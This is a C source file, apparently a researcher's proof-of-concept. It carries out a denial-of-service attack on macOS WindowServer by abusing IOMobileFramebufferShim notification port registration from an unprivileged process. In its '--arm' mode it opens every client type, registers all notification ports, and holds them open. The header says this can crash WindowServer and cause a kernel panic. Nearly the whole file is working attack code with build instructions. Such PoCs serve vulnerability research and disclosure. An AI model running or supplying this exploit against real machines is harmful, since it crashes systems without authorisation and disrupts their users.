/*
 * dcp_windowserver_dos.c — WindowServer DoS via DCP notification port starvation
 *
 * Registers for all 8 notification types on IOMobileFramebufferShim,
 * starving WindowServer of display events. On Air M5 (3 pipelines),
 * this causes WindowServer to crash twice → kernel panic via watchdog.
 *
 * On Neo (1 pipeline), effect may be reduced but still demonstrates
 * the notification port registration vulnerability.
 *
 * WARNING: This MAY cause a kernel panic (watchdog timeout).
 *
 * Build: clang -g -framework IOKit -framework CoreFoundation \
 *        -o dcp_windowserver_dos dcp_windowserver_dos.c
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>

#define MAX_INSTANCES 4
#define MAX_TYPES 6
#define MAX_NOTIF 8

int main(int argc, char **argv) {
    int dry_run = 1;  /* Default: dry run (just open, don't register notifications) */

    if (argc > 1 && strcmp(argv[1], "--arm") == 0) {
        dry_run = 0;
        printf("WARNING: Armed mode — will register notification ports.\n");
        printf("This may cause WindowServer crash / kernel panic.\n");
        printf("Press Ctrl+C within 5 seconds to abort...\n");
        sleep(5);
    }

    printf("DCP WindowServer DoS PoC\n");
    printf("========================\n");
    printf("PID: %d, UID: %d\n", getpid(), getuid());
    printf("Mode: %s\n\n", dry_run ? "DRY RUN (safe)" : "ARMED (dangerous)");

    /* Find all IOMobileFramebufferShim instances */
    io_iterator_t iter;
    kern_return_t kr = IOServiceGetMatchingServices(
        kIOMainPortDefault,
        IOServiceMatching("IOMobileFramebufferShim"),
        &iter);

    if (kr != KERN_SUCCESS) {
        printf("No IOMobileFramebufferShim found (kr=0x%x)\n", kr);
        return 1;
    }

    io_service_t service;
    int instance_count = 0;
    io_connect_t connections[MAX_INSTANCES * MAX_TYPES];
    int total_conns = 0;

    while ((service = IOIteratorNext(iter)) != 0) {
        /* Get instance name */
        io_name_t name;
        IORegistryEntryGetName(service, name);
        printf("Found: %s (instance %d)\n", name, instance_count);

        /* Open all 6 client types */
        for (uint32_t type = 0; type < MAX_TYPES; type++) {
            io_connect_t conn;
            kr = IOServiceOpen(service, mach_task_self(), type, &conn);
            if (kr == KERN_SUCCESS) {
                printf("  type %u: opened (conn=0x%x)\n", type, conn);
                connections[total_conns++] = conn;

                if (!dry_run) {
                    /* Register for all 8 notification types */
                    for (uint32_t notif = 0; notif < MAX_NOTIF; notif++) {
                        mach_port_t port;
                        mach_port_allocate(mach_task_self(),
                                          MACH_PORT_RIGHT_RECEIVE, &port);

                        kr = IOConnectSetNotificationPort(conn, notif, port, 0);
                        if (kr == KERN_SUCCESS) {
                            printf("    notif %u: REGISTERED\n", notif);
                        } else {
                            printf("    notif %u: failed (0x%x)\n", notif, kr);
                            mach_port_deallocate(mach_task_self(), port);
                        }
                    }
                }
            } else {
                printf("  type %u: failed (0x%x)\n", type, kr);
            }
        }

        IOObjectRelease(service);
        instance_count++;
    }
    IOObjectRelease(iter);

    printf("\n=== Summary ===\n");
    printf("Instances found: %d\n", instance_count);
    printf("Connections opened: %d\n", total_conns);

    if (dry_run) {
        printf("\nDRY RUN complete. All IOMobileFramebufferShim instances are\n");
        printf("accessible from unprivileged (uid=%d, no entitlements).\n", getuid());
        printf("\nTo arm (WILL LIKELY CAUSE KERNEL PANIC):\n");
        printf("  %s --arm\n", argv[0]);
    } else {
        printf("\nNotification ports registered. Holding connections open...\n");
        printf("WindowServer should lose display events within seconds.\n");
        printf("If kernel panic occurs, reboot will follow in ~120s.\n");
        printf("Press Ctrl+C to release and exit cleanly.\n");

        /* Hold connections open to maintain notification port starvation */
        while (1) {
            sleep(1);
        }
    }

    /* Cleanup */
    for (int i = 0; i < total_conns; i++) {
        IOServiceClose(connections[i]);
    }

    return 0;
}
